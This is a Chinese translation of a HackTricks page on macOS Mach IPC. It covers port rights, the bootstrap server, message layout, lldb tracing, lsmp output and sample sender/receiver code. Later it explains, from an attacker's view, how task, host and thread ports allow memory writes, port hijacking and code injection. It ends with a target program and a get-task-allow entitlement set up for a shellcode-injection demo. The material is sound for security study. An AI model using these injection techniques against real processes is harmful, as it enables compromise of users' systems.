# <span class="translation-source-anchor" id="macos-ipc---inter-process-communication"></span>macOS IPC - 进程间通信

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="mach-messaging-via-ports"></span><span class="translation-source-anchor" id="通过-ports-进行-mach-messaging"></span>通过端口进行 Mach 消息传递

### 基本信息

Mach 使用 **任务** 作为共享资源的 **最小单位**，每个任务可以包含 **多个线程**。这些 **任务和线程与 POSIX 进程和线程一一对应**。

任务之间通过 Mach 进程间通信（IPC）进行通信，使用的是单向通信通道。**消息在端口之间传递**，端口相当于由内核管理的 **消息队列**。

**端口** 是 Mach IPC 的 **基本** 元素。它可以用于 **发送和接收消息**。

每个进程都有一张 **IPC 表**，其中可以找到该进程的 **Mach 端口**。Mach 端口的名称实际上是一个数字（指向内核对象的指针）。

进程还可以将端口名称及其某些权限发送 **给另一个任务**，内核会使相应条目出现在 **另一个任务的 IPC 表中**。

### <span class="translation-source-anchor" id="port-rights"></span>端口权限

端口权限决定任务可以执行哪些操作，是这种通信的关键。可能的 **端口权限** 包括（[定义来自此处](https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html)）：<sup>[[1]](#references)</sup>

- **接收权限**，允许接收发送到端口的消息。Mach 端口是 MPSC（多生产者、单消费者）队列，这意味着在整个系统中，每个端口始终只能有 **一个接收权限**（这与管道不同：多个进程都可以持有指向同一管道读取端的文件描述符）。
  - **拥有接收权限的任务** 可以接收消息并 **创建发送权限**，从而允许发送消息。最初，只有 **任务自身才对其端口拥有接收权限**。
  - 如果接收权限的持有者 **终止** 或撤销该权限，**发送权限就会失效（成为死名称）。**
- **发送权限**，允许向端口发送消息。
  - 发送权限可以 **克隆**，因此拥有发送权限的任务可以克隆该权限，并 **将其授予第三个任务**。
  - 请注意，**端口权限** 也可以通过 Mach 消息 **传递**。
- **单次发送权限**，允许向端口发送一条消息，之后该权限便会消失。
  - 这种权限 **不能** 被 **克隆**，但可以 **转移**。
- **端口集权限**，表示的是一个 _端口集_，而不是单个端口。从端口集出队一条消息，就是从它包含的某个端口出队一条消息。端口集可用于同时监听多个端口，很像 Unix 中的 `select`/`poll`/`epoll`/`kqueue`。
- **死名称**，它并不是真正的端口权限，而只是一个占位符。端口被销毁后，指向该端口的所有现有端口权限都会变成死名称。

**任务可以将 SEND 权限转让给其他任务**，使其能够发送回复消息。**SEND 权限也可以被克隆，因此一个任务可以复制该权限并将其授予第三个任务**。这与称为 **bootstrap server** 的中间进程相结合，使任务之间能够有效通信。

### <span class="translation-source-anchor" id="file-ports"></span>文件端口

文件端口允许将文件描述符封装在 Mach 端口中（使用 Mach 端口权限）。可以创建一个 `fileport` 从给定的文件描述符，使用 `fileport_makeport` 并从一个……创建文件描述符 `fileport` 与 `fileport_makefd`.

### <span class="translation-source-anchor" id="establishing-a-communication"></span>建立通信

如前所述，可以通过 Mach 消息发送权限，但是，如果你尚未拥有发送 Mach 消息所需的权限，就**无法发送权限**。那么，第一次通信是如何建立的呢？

这就需要用到 **bootstrap server**（在 mac 上是 **launchd**）：由于**所有人都可以获得向 bootstrap server 发送消息的 SEND 权限**，因此可以请求它授予向另一个进程发送消息的权限：

1. 任务 **A** 创建一个**新端口**，获得该端口的 **RECEIVE 权限**。
2. 任务 **A** 作为 RECEIVE 权限的持有者，为该端口**生成一个 SEND 权限**。
3. 任务 **A** 与 **bootstrap server** 建立**连接**，并**将最初创建的端口的 SEND 权限发送给它**。
   - 请记住，任何人都可以获得向 bootstrap server 发送消息的 SEND 权限。
4. 任务 A 发送一个 `bootstrap_register` 向 bootstrap 服务器发送消息，以便**将给定端口与某个名称关联**，例如 `com.apple.taska`
5. 任务 **B** 与 **bootstrap server** 交互，针对该服务名称执行 bootstrap **查找服务**（`bootstrap_lookup`)。因此，为了让 bootstrap 服务器能够响应，任务 B 会在查询消息中向它发送一个 **SEND 权限，指向任务 B 先前创建的端口**。如果查询成功，**服务器会复制从任务 A 收到的 SEND 权限**，并**将其传递给任务 B**。
   - 请记住，任何人都可以获得向 bootstrap 服务器发送消息的 SEND 权限。
6. 凭借这个 SEND 权限，**任务 B** 就能够**向任务 A****发送****消息**。
7. 对于双向通信，通常由任务 **B** 创建一个具有 **RECEIVE** 权限和 **SEND** 权限的新端口，并将 **SEND 权限提供给任务 A**，以便任务 A 可以向任务 B 发送消息（双向通信）。

bootstrap 服务器**无法验证**任务所声称的服务名称。这意味着，某个**任务**可能**冒充任何系统任务**，例如谎称自己拥有**授权服务名称**，然后批准所有请求。

因此，Apple 将**系统提供的服务名称**存储在安全配置文件中，这些文件位于受 **SIP 保护**的目录内： `/System/Library/LaunchDaemons` 和 `/System/Library/LaunchAgents`. 除了每个服务名称，还会**存储关联的二进制文件**。bootstrap 服务器会为这些服务名称中的每一个创建并持有一个 **RECEIVE 权限**。

对于这些预定义服务，**查找过程略有不同**。查找服务名称时，launchd 会动态启动该服务。新流程如下：

- 任务 **B** 发起对某个服务名称的 bootstrap **查找**。
- **launchd** 检查该任务是否正在运行；如果没有，就**启动**它。
- 任务 **A**（该服务）执行 **bootstrap 签入**（`bootstrap_check_in()`）。此时，**bootstrap** 服务器创建一个 SEND 权限并将其保留，然后**将 RECEIVE 权限转交给任务 A**。
- launchd 复制该 **SEND 权限并将其发送给任务 B**。
- 任务 **B** 创建一个同时具有 **RECEIVE** 权限和 **SEND** 权限的新端口，并将 **SEND 权限交给任务 A**（该服务），以便任务 A 向任务 B 发送消息（双向通信）。

不过，这一过程仅适用于预定义的系统任务。非系统任务仍按前文所述的方式运行，因此可能允许身份冒充。

> [!CAUTION]
> 因此，launchd 绝不能崩溃，否则整个系统都会崩溃。

### <span class="translation-source-anchor" id="a-mach-message"></span>Mach 消息

[在此查看更多信息](https://sector7.computest.nl/post/2023-10-xpc-audit-token-spoofing/)<sup>[[4]](#references)</sup>

`mach_msg` 函数本质上是一个系统调用，用于发送和接收 Mach 消息。该函数要求将待发送的消息作为第一个参数。消息必须以 `mach_msg_header_t` 结构开头，后面跟着实际的消息内容。该结构定义如下：

```c
typedef struct {
	mach_msg_bits_t               msgh_bits;
	mach_msg_size_t               msgh_size;
	mach_port_t                   msgh_remote_port;
	mach_port_t                   msgh_local_port;
	mach_port_name_t              msgh_voucher_port;
	mach_msg_id_t                 msgh_id;
} mach_msg_header_t;
```

拥有 _**接收权**_ 的进程可以在 Mach 端口上接收消息。相反，**发送方**会获得 _**发送权**_ 或 _**单次发送权**_。单次发送权只能用于发送一条消息，之后便会失效。<sup>[[11]](#references)</sup>

第一个字段 **`msgh_bits`** 是位图：

- 第一位（最高有效位）用于指示消息是否为复杂消息（下文将进一步说明）
- 第 3 位和第 4 位由内核使用
- **第 2 个字节中最低有效的 5 位**可用于 **voucher**：另一种用于发送键值组合的端口类型。
- **第 3 个字节中最低有效的 5 位**可用于**本地端口**
- **第 4 个字节中最低有效的 5 位**可用于**远程端口**

可以在 voucher、本地端口和远程端口中指定的类型如下（摘自 [**mach/message.h**](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html)）：<sup>[[5]](#references)</sup>

```c
#define MACH_MSG_TYPE_MOVE_RECEIVE      16      /* Must hold receive right */
#define MACH_MSG_TYPE_MOVE_SEND         17      /* Must hold send right(s) */
#define MACH_MSG_TYPE_MOVE_SEND_ONCE    18      /* Must hold sendonce right */
#define MACH_MSG_TYPE_COPY_SEND         19      /* Must hold send right(s) */
#define MACH_MSG_TYPE_MAKE_SEND         20      /* Must hold receive right */
#define MACH_MSG_TYPE_MAKE_SEND_ONCE    21      /* Must hold receive right */
#define MACH_MSG_TYPE_COPY_RECEIVE      22      /* NOT VALID */
#define MACH_MSG_TYPE_DISPOSE_RECEIVE   24      /* must hold receive right */
#define MACH_MSG_TYPE_DISPOSE_SEND      25      /* must hold send right(s) */
#define MACH_MSG_TYPE_DISPOSE_SEND_ONCE 26      /* must hold sendonce right */
```

例如，`MACH_MSG_TYPE_MAKE_SEND_ONCE` 可用于**指示**应为此端口派生并转移一个**仅发送一次**的**权限**。也可以指定 `MACH_PORT_NULL`，以防止接收方回复。

为了实现便捷的**双向通信**，进程可以在 Mach **消息头**中指定一个 **Mach 端口**，称为 _回复端口_（**`msgh_local_port`**），消息的**接收方**可以通过该端口**发送回复**。

> [!TIP]
> 请注意，这种双向通信用于预期收到回复的 XPC 消息（`xpc_connection_send_message_with_reply` 和 `xpc_connection_send_message_with_reply_sync`）。但如前所述，为建立双向通信，**通常会创建不同的端口**。

消息头的其他字段包括：

- `msgh_size`：整个数据包的大小。
- `msgh_remote_port`：发送此消息所使用的端口。
- `msgh_voucher_port`：[Mach voucher](https://robert.sesek.com/2023/6/mach_vouchers.html)。
- `msgh_id`：此消息的 ID，由接收方解释。

> [!CAUTION]
> 请注意，**Mach 消息通过 `mach port` 发送**。它是内置于 Mach 内核中的通信通道，采用**单个接收方**、**多个发送方**的模式。**多个进程**可以向一个 Mach 端口**发送消息**，但在任何时刻，只有**单个进程能够从中读取**。

消息由 **`mach_msg_header_t`** 头部、后续的**消息体**以及**尾部**（如果有）组成，并且可以授予回复该消息的权限。在这些情况下，内核只需将消息从一个任务传递给另一个任务。

**尾部**是**由内核添加到消息中的信息**（用户无法设置），可以在接收消息时通过标志 `MACH_RCV_TRAILER_<trailer_opt>` 请求获取（可请求的信息有多种）。

#### <span class="translation-source-anchor" id="complex-messages"></span>复杂消息

不过，还有其他更**复杂**的消息，例如传递额外端口权限或共享内存的消息。在这些情况下，内核还需要将这些对象发送给接收方。此时，消息头 `msgh_bits` 的最高有效位会被置位。

可传递的描述符定义在 [**`mach/message.h`**](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html)：<sup>[[5]](#references)</sup>

```c
#define MACH_MSG_PORT_DESCRIPTOR                0
#define MACH_MSG_OOL_DESCRIPTOR                 1
#define MACH_MSG_OOL_PORTS_DESCRIPTOR           2
#define MACH_MSG_OOL_VOLATILE_DESCRIPTOR        3
#define MACH_MSG_GUARDED_PORT_DESCRIPTOR        4

#pragma pack(push, 4)

typedef struct{
	natural_t                     pad1;
	mach_msg_size_t               pad2;
	unsigned int                  pad3 : 24;
	mach_msg_descriptor_type_t    type : 8;
} mach_msg_type_descriptor_t;
```

在 32 位系统中，所有描述符均为 12B，描述符类型位于第 11 个字节。在 64 位系统中，描述符的大小各不相同。

> [!CAUTION]
> 内核会将描述符从一个任务复制到另一个任务，但会先**在内核内存中创建一个副本**。这种被称为“Feng Shui”的技术已在多个漏洞利用中被滥用：让进程向自身发送描述符，从而使**内核在其内存中复制数据**。随后，该进程可以接收这些消息（内核会释放它们）。
>
> 也可以**向存在漏洞的进程发送端口权限**，这些端口权限会直接出现在该进程中（即使该进程并未处理它们）。

### <span class="translation-source-anchor" id="mac-ports-apis"></span>Mac 端口 API

请注意，端口与任务命名空间相关联，因此创建或查找端口时，也会查询任务命名空间（详见 `mach/mach_port.h`）：<sup>[[6]](#references)</sup>

- **`mach_port_allocate` | `mach_port_construct`**：**创建**端口。
  - `mach_port_allocate` 也可以创建**端口集**：获得一组端口的接收权限。每当收到消息时，都会标明消息来自哪个端口。
- `mach_port_allocate_name`：更改端口名称（默认为 32 位整数）
- `mach_port_names`：获取目标的端口名称
- `mach_port_type`：获取任务对某个名称拥有的权限
- `mach_port_rename`：重命名端口（类似于对文件描述符使用 dup2）
- `mach_port_allocate`：分配新的 RECEIVE、PORT_SET 或 DEAD_NAME
- `mach_port_insert_right`：在拥有 RECEIVE 权限的端口上创建新的权限
- `mach_port_...`
- **`mach_msg`** | **`mach_msg_overwrite`**：用于**发送和接收 Mach 消息**的函数。overwrite 版本允许为接收消息指定不同的缓冲区（另一个版本则会复用原缓冲区）。

### <span class="translation-source-anchor" id="debug-mach_msg"></span>调试 mach_msg

由于 **`mach_msg`** 和 **`mach_msg_overwrite`** 是用于发送和接收消息的函数，因此在这些函数上设置断点，就可以检查发送和接收的消息。

例如，可以开始调试任何你能够调试的应用程序，因为它会加载 **`libSystem.B`，而后者会使用此函数**。

<pre class="language-armasm"><code class="lang-armasm"><strong>(lldb) b mach_msg
</strong>Breakpoint 1: where = libsystem_kernel.dylib`mach_msg, address = 0x00000001803f6c20
<strong>(lldb) r
</strong>Process 71019 launched: '/Users/carlospolop/Desktop/sandboxedapp/SandboxedShellAppDown.app/Contents/MacOS/SandboxedShellApp' (arm64)
Process 71019 stopped
* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
    frame #0: 0x0000000181d3ac20 libsystem_kernel.dylib`mach_msg
libsystem_kernel.dylib`mach_msg:
->  0x181d3ac20 <+0>:  pacibsp
    0x181d3ac24 <+4>:  sub    sp, sp, #0x20
    0x181d3ac28 <+8>:  stp    x29, x30, [sp, #0x10]
    0x181d3ac2c <+12>: add    x29, sp, #0x10
Target 0: (SandboxedShellApp) stopped.
<strong>(lldb) bt
</strong>* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
  * frame #0: 0x0000000181d3ac20 libsystem_kernel.dylib`mach_msg
    frame #1: 0x0000000181ac3454 libxpc.dylib`_xpc_pipe_mach_msg + 56
    frame #2: 0x0000000181ac2c8c libxpc.dylib`_xpc_pipe_routine + 388
    frame #3: 0x0000000181a9a710 libxpc.dylib`_xpc_interface_routine + 208
    frame #4: 0x0000000181abbe24 libxpc.dylib`_xpc_init_pid_domain + 348
    frame #5: 0x0000000181abb398 libxpc.dylib`_xpc_uncork_pid_domain_locked + 76
    frame #6: 0x0000000181abbbfc libxpc.dylib`_xpc_early_init + 92
    frame #7: 0x0000000181a9583c libxpc.dylib`_libxpc_initializer + 1104
    frame #8: 0x000000018e59e6ac libSystem.B.dylib`libSystem_initializer + 236
    frame #9: 0x0000000181a1d5c8 dyld`invocation function for block in dyld4::Loader::findAndRunAllInitializers(dyld4::RuntimeState&) const::$_0::operator()() const + 168
</code></pre>

要获取 **`mach_msg`** 的参数，请检查寄存器。以下是这些参数（摘自 [mach/message.h](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html)）：

```c
__WATCHOS_PROHIBITED __TVOS_PROHIBITED
extern mach_msg_return_t        mach_msg(
	mach_msg_header_t *msg,
	mach_msg_option_t option,
	mach_msg_size_t send_size,
	mach_msg_size_t rcv_size,
	mach_port_name_t rcv_name,
	mach_msg_timeout_t timeout,
	mach_port_name_t notify);
```

从注册表中获取值：

```armasm
reg read $x0 $x1 $x2 $x3 $x4 $x5 $x6
      x0 = 0x0000000124e04ce8 ;mach_msg_header_t (*msg)
      x1 = 0x0000000003114207 ;mach_msg_option_t (option)
      x2 = 0x0000000000000388 ;mach_msg_size_t (send_size)
      x3 = 0x0000000000000388 ;mach_msg_size_t (rcv_size)
      x4 = 0x0000000000001f03 ;mach_port_name_t (rcv_name)
      x5 = 0x0000000000000000 ;mach_msg_timeout_t (timeout)
      x6 = 0x0000000000000000 ;mach_port_name_t (notify)
```

检查消息头，核查第一个参数：

```armasm
(lldb) x/6w $x0
0x124e04ce8: 0x00131513 0x00000388 0x00000807 0x00001f03
0x124e04cf8: 0x00000b07 0x40000322

; 0x00131513 -> mach_msg_bits_t (msgh_bits) = 0x13 (MACH_MSG_TYPE_COPY_SEND) in local | 0x1500 (MACH_MSG_TYPE_MAKE_SEND_ONCE) in remote | 0x130000 (MACH_MSG_TYPE_COPY_SEND) in voucher
; 0x00000388 -> mach_msg_size_t (msgh_size)
; 0x00000807 -> mach_port_t (msgh_remote_port)
; 0x00001f03 -> mach_port_t (msgh_local_port)
; 0x00000b07 -> mach_port_name_t (msgh_voucher_port)
; 0x40000322 -> mach_msg_id_t (msgh_id)
```

这种类型的 `mach_msg_bits_t` 很常见，用于允许回复。

### <span class="translation-source-anchor" id="enumerate-ports"></span>枚举端口

```bash
lsmp -p <pid>

sudo lsmp -p 1
Process (1) : launchd
  name      ipc-object    rights     flags   boost  reqs  recv  send sonce oref  qlimit  msgcount  context            identifier  type
---------   ----------  ----------  -------- -----  ---- ----- ----- ----- ----  ------  --------  ------------------ ----------- ------------
0x00000203  0x181c4e1d  send        --------        ---            2                                                  0x00000000  TASK-CONTROL SELF (1) launchd
0x00000303  0x183f1f8d  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x00000403  0x183eb9dd  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x0000051b  0x1840cf3d  send        --------        ---            2        ->        6         0  0x0000000000000000 0x00011817  (380) WindowServer
0x00000603  0x183f698d  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x0000070b  0x175915fd  recv,send   ---GS---     0  ---      1     2         Y        5         0  0x0000000000000000
0x00000803  0x1758794d  send        --------        ---            1                                                  0x00000000  CLOCK
0x0000091b  0x192c71fd  send        --------        D--            1        ->        1         0  0x0000000000000000 0x00028da7  (418) runningboardd
0x00000a6b  0x1d4a18cd  send        --------        ---            2        ->       16         0  0x0000000000000000 0x00006a03  (92247) Dock
0x00000b03  0x175a5d4d  send        --------        ---            2        ->       16         0  0x0000000000000000 0x00001803  (310) logd
[...]
0x000016a7  0x192c743d  recv,send   --TGSI--     0  ---      1     1         Y       16         0  0x0000000000000000
                  +     send        --------        ---            1         <-                                       0x00002d03  (81948) seserviced
                  +     send        --------        ---            1         <-                                       0x00002603  (74295) passd
                  [...]
```

**name** 是分配给端口的默认名称（注意它的前 3 个字节是如何**递增**的）。**`ipc-object`** 是该端口经过**混淆**的唯一**标识符**。\
另请注意，只有 **`send`** 权限的端口如何**标识其所有者**（端口名称 + pid）。\
还请注意，**`+`** 用于表示**连接到同一端口的其他任务**。

还可以使用 [**procesxp**](https://www.newosxbook.com/tools/procexp.html) 查看**已注册的服务名称**（由于需要 `com.apple.system-task-port`，必须禁用 SIP）：

```
procesp 1 ports
```

你可以在 iOS 中安装此工具，从 [http://newosxbook.com/tools/binpack64-256.tar.gz](http://newosxbook.com/tools/binpack64-256.tar.gz) 下载即可。

### <span class="translation-source-anchor" id="code-example"></span>代码示例

注意，**发送方**如何**分配**一个端口，为名称 `org.darlinghq.example` 创建一个 **发送权**，并将其发送给 **bootstrap 服务器**；同时，发送方请求该名称的 **发送权**，并用它**发送消息**。<sup>[[1]](#references)</sup>

{{#tabs}}
{{#tab name="receiver.c"}}

```c
// Code from https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html
// gcc receiver.c -o receiver

#include <stdio.h>
#include <mach/mach.h>
#include <servers/bootstrap.h>

int main() {

    // Create a new port.
    mach_port_t port;
    kern_return_t kr = mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &port);
    if (kr != KERN_SUCCESS) {
        printf("mach_port_allocate() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("mach_port_allocate() created port right name %d\n", port);


    // Give us a send right to this port, in addition to the receive right.
    kr = mach_port_insert_right(mach_task_self(), port, port, MACH_MSG_TYPE_MAKE_SEND);
    if (kr != KERN_SUCCESS) {
        printf("mach_port_insert_right() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("mach_port_insert_right() inserted a send right\n");


    // Send the send right to the bootstrap server, so that it can be looked up by other processes.
    kr = bootstrap_register(bootstrap_port, "org.darlinghq.example", port);
    if (kr != KERN_SUCCESS) {
        printf("bootstrap_register() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("bootstrap_register()'ed our port\n");


    // Wait for a message.
    struct {
        mach_msg_header_t header;
        char some_text[10];
        int some_number;
        mach_msg_trailer_t trailer;
    } message;

    kr = mach_msg(
        &message.header,  // Same as (mach_msg_header_t *) &message.
        MACH_RCV_MSG,     // Options. We're receiving a message.
        0,                // Size of the message being sent, if sending.
        sizeof(message),  // Size of the buffer for receiving.
        port,             // The port to receive a message on.
        MACH_MSG_TIMEOUT_NONE,
        MACH_PORT_NULL    // Port for the kernel to send notifications about this message to.
    );
    if (kr != KERN_SUCCESS) {
        printf("mach_msg() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("Got a message\n");

    message.some_text[9] = 0;
    printf("Text: %s, number: %d\n", message.some_text, message.some_number);
}
```

{{#endtab}}

{{#tab name="sender.c"}}

```c
// Code from https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html
// gcc sender.c -o sender

#include <stdio.h>
#include <mach/mach.h>
#include <servers/bootstrap.h>

int main() {

    // Lookup the receiver port using the bootstrap server.
    mach_port_t port;
    kern_return_t kr = bootstrap_look_up(bootstrap_port, "org.darlinghq.example", &port);
    if (kr != KERN_SUCCESS) {
        printf("bootstrap_look_up() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("bootstrap_look_up() returned port right name %d\n", port);


    // Construct our message.
    struct {
        mach_msg_header_t header;
        char some_text[10];
        int some_number;
    } message;

    message.header.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_COPY_SEND, 0);
    message.header.msgh_remote_port = port;
    message.header.msgh_local_port = MACH_PORT_NULL;

    strncpy(message.some_text, "Hello", sizeof(message.some_text));
    message.some_number = 35;

    // Send the message.
    kr = mach_msg(
        &message.header,  // Same as (mach_msg_header_t *) &message.
        MACH_SEND_MSG,    // Options. We're sending a message.
        sizeof(message),  // Size of the message being sent.
        0,                // Size of the buffer for receiving.
        MACH_PORT_NULL,   // A port to receive a message on, if receiving.
        MACH_MSG_TIMEOUT_NONE,
        MACH_PORT_NULL    // Port for the kernel to send notifications about this message to.
    );
    if (kr != KERN_SUCCESS) {
        printf("mach_msg() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("Sent a message\n");
}
```

{{#endtab}}
{{#endtabs}}

## <span class="translation-source-anchor" id="privileged-ports"></span>特权端口

某些特殊端口允许对其拥有 **SEND** 权限的任务 **执行某些敏感操作或访问某些敏感数据**。从攻击者的角度来看，这些端口值得关注，因为它们不仅具有这些能力，而且还可以 **在任务之间共享 SEND 权限**。

### <span class="translation-source-anchor" id="host-special-ports"></span>主机特殊端口

这些端口用数字表示。

可以通过调用 **`host_get_special_port`** 获取 **SEND** 权限，通过调用 **`host_set_special_port`** 获取 **RECEIVE** 权限。不过，这两个调用都需要只有 root 才能访问的 **`host_priv`** 端口。此外，过去 root 可以调用 **`host_set_special_port`** 并劫持任意端口；例如，劫持 `HOST_KEXTD_PORT` 就可以绕过代码签名（现在 SIP 已阻止这种做法）。

这些端口分为两组：**前 7 个端口由内核拥有**，其中第 1 个是 `HOST_PORT`，第 2 个是 `HOST_PRIV_PORT`，第 3 个是 `HOST_IO_MASTER_PORT`，第 7 个是 `HOST_MAX_SPECIAL_KERNEL_PORT`。\
**从**编号 **8** 开始的端口 **由系统守护进程拥有**，可以在 [**`host_special_ports.h`**](https://opensource.apple.com/source/xnu/xnu-4570.1.46/osfmk/mach/host_special_ports.h.auto.html) 中找到它们的声明。

- **主机端口**：如果进程拥有此端口的 **SEND** 权限，就可以通过调用其例程获取有关 **系统** 的 **信息**，例如：
  - `host_processor_info`：获取处理器信息
  - `host_info`：获取主机信息
  - `host_virtual_physical_table_info`：虚拟/物理页表（需要 MACH_VMDEBUG）
  - `host_statistics`：获取主机统计信息
  - `mach_memory_info`：获取内核内存布局
- **主机特权端口**：拥有此端口 **SEND** 权限的进程可以执行 **特权操作**，例如显示启动数据或尝试加载内核扩展。要获得此权限，**进程必须是 root**。
  - 此外，要调用 **`kext_request`** API，还需要其他授权 **`com.apple.private.kext*`**，而这些授权只授予 Apple 二进制文件。
  - 还可以调用以下例程：
    - `host_get_boot_info`：获取 `machine_boot_info()`
    - `host_priv_statistics`：获取特权统计信息
    - `vm_allocate_cpm`：分配连续物理内存
    - `host_processors`：向主机处理器发送权限
    - `mach_vm_wire`：使内存驻留
  - 由于 **root** 可以获得此权限，因此可以调用 `host_set_[special/exception]_port[s]` 来 **劫持主机特殊端口或异常端口**。

可以通过运行以下命令 **查看所有主机特殊端口**：

```bash
procexp all ports | grep "HSP"
```

### <span class="translation-source-anchor" id="task-special-ports"></span>任务特殊端口

这些端口是为众所周知的服务保留的。可以通过调用 `task_[get/set]_special_port` 来获取或设置它们。它们可以在 `task_special_ports.h` 中找到：

```c
typedef	int	task_special_port_t;

#define TASK_KERNEL_PORT	1	/* Represents task to the outside
					   world.*/
#define TASK_HOST_PORT		2	/* The host (priv) port for task.  */
#define TASK_BOOTSTRAP_PORT	4	/* Bootstrap environment for task. */
#define TASK_WIRED_LEDGER_PORT	5	/* Wired resource ledger for task. */
#define TASK_PAGED_LEDGER_PORT	6	/* Paged resource ledger for task. */
```

从 [这里](https://web.mit.edu/darwin/src/modules/xnu/osfmk/man/task_get_special_port.html):<sup>[[8]](#references)</sup>

- **TASK_KERNEL_PORT**\[task-self 发送权]: 用于控制此任务的端口。用于发送影响此任务的消息。这是 **mach_task_self（见下文“任务端口”）** 返回的端口。
- **TASK_BOOTSTRAP_PORT**\[bootstrap 发送权]: 此任务的 bootstrap 端口。用于发送请求，以获取其他系统服务端口。
- **TASK_HOST_NAME_PORT**\[host-self 发送权]: 用于请求所在主机信息的端口。这是 **mach_host_self** 返回的端口。
- **TASK_WIRED_LEDGER_PORT**\[ledger 发送权]: 用于标识此任务从中获取其常驻内核内存的来源的端口。
- **TASK_PAGED_LEDGER_PORT**\[ledger 发送权]: 用于标识此任务从中获取其默认托管内存的来源的端口。

### <span class="translation-source-anchor" id="task-ports"></span>任务端口

最初，Mach 没有“进程”，而是有“任务”；任务更像是线程的容器。Mach 与 BSD 合并后，**每个任务都与一个 BSD 进程相关联**。因此，每个 BSD 进程都具备其作为进程所需的信息，而每个 Mach 任务也有自己的内部机制（不存在的 pid 0 除外，它是 the `kernel_task`).

与此相关的函数有两个，非常值得关注：<sup>[[7]](#references)</sup>

- `task_for_pid(target_task_port, pid, &task_port_of_pid)`：获取与所指定的……相关的任务的任务端口的 SEND 权限 `pid` 并将其交给指定的对象 `target_task_port` （这通常是使用了 `mach_task_self()`, 但也可能是另一个任务中的 SEND 端口。)
- `pid_for_task(task, &pid)`：给定某个任务的 SEND 权限，找出该任务对应的 PID。

为了在该任务内执行操作，该任务需要一个 `SEND` 调用自身的权限 `mach_task_self()` (它使用 `task_self_trap` (28))。拥有此权限的任务可以执行多种操作，例如：

- `task_threads`: 获取该任务所有线程的任务端口的 SEND 权限
- `task_info`: 获取有关任务的信息
- `task_suspend/resume`: 暂停或恢复任务
- `task_[get/set]_special_port`
- `thread_create`: 创建线程
- `task_[get/set]_state`: 控制任务状态
- 更多内容可在 [**mach/task.h** 中找到](https://github.com/phracker/MacOSX-SDKs/blob/master/MacOSX11.3.sdk/System/Library/Frameworks/Kernel.framework/Versions/A/Headers/mach/task.h)

> [!CAUTION]
> 请注意，如果拥有 **另一个任务** 的任务端口的 SEND 权限，就可以对该任务执行此类操作。

此外，任务端口也是 **`vm_map`** 端口，允许调用方通过诸如以下函数在任务内部**读取和操作内存** `vm_read()` 和 `vm_write()`. 这意味着，对另一个任务的任务端口拥有 SEND 权限的任务可以**向该任务注入代码**。

请记住，由于**内核也是一个任务**，如果有人设法获得对 **`kernel_task`** 的 **SEND 权限**，它就能让内核执行任意操作（越狱）。

- 调用 `mach_task_self()` 为调用方任务**获取此端口的名称**。此端口仅在 **继承** 时跨越 **`exec()`**；使用以下内容创建了一个新任务 `fork()` 获得一个新的任务端口（作为一种特殊情况，任务在……之后也会获得一个新的任务端口 `exec()`在 suid 二进制文件中）。生成任务并获取其端口的唯一方法是执行[“端口交换流程”](https://robert.sesek.com/2014/1/changes_to_xnu_mach_ipc.html) 在进行一项 `fork()`.
- 这些是访问该端口的限制（来自 `macos_task_policy` 从二进制文件中 `AppleMobileFileIntegrity`):
  - 如果应用具有 **`com.apple.security.get-task-allow` 权限**，**同一用户可以访问任务端口**（通常由 Xcode 添加，用于调试）。**公证**流程不允许在正式发布版本中使用它。
  - 具有 **`com.apple.system-task-ports`** entitlement 可以获取**任何进程的 task port**，但内核除外。在旧版本中，它被称为 **`task_for_pid-allow`**。这仅授予 Apple 应用程序。
  - **Root 可以访问任务端口**，但仅限于**未**使用**加固**运行时编译的应用（且并非来自 Apple）。

**任务名称端口：** _任务端口_ 的非特权版本。它引用任务，但不允许控制任务。似乎唯一能通过它使用的是 `task_info()`.

### <span class="translation-source-anchor" id="thread-ports"></span>线程端口

线程也有与之关联的端口，调用 **`task_threads`** 的任务可以看到这些端口 和来自处理器的 `processor_set_threads`。对线程端口拥有 SEND 权限，就可以使用来自该 `thread_act` 子系统，例如：

- `thread_terminate`
- `thread_[get/set]_state`
- `act_[get/set]_state`
- `thread_[suspend/resume]`
- `thread_info`
- ...

任何线程都可以通过调用以下内容获取此端口 **`mach_thread_sef`**.

### <span class="translation-source-anchor" id="shellcode-injection-in-thread-via-task-port"></span>通过任务端口向线程注入 shellcode

你可以从以下位置获取 shellcode：


{{#ref}}
../../macos-apps-inspecting-debugging-and-fuzzing/arm64-basic-assembly.md
{{#endref}}

{{#tabs}}
{{#tab name="mysleep.m"}}

```objectivec
// clang -framework Foundation mysleep.m -o mysleep
// codesign --entitlements entitlements.plist -s - mysleep

#import <Foundation/Foundation.h>

double performMathOperations() {
    double result = 0;
    for (int i = 0; i < 10000; i++) {
        result += sqrt(i) * tan(i) - cos(i);
    }
    return result;
}

int main(int argc, const char * argv[]) {
    @autoreleasepool {
        NSLog(@"Process ID: %d", [[NSProcessInfo processInfo]
processIdentifier]);
        while (true) {
            [NSThread sleepForTimeInterval:5];

            performMathOperations();  // Silent action

            [NSThread sleepForTimeInterval:5];
        }
    }
    return 0;
}
```

{{#endtab}}

{{#tab name="entitlements.plist"}}

```xml
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>com.apple.security.get-task-allow</key>
    <true/>
</dict>
</plist>
```

{{#endtab}}
{{#endtabs}}

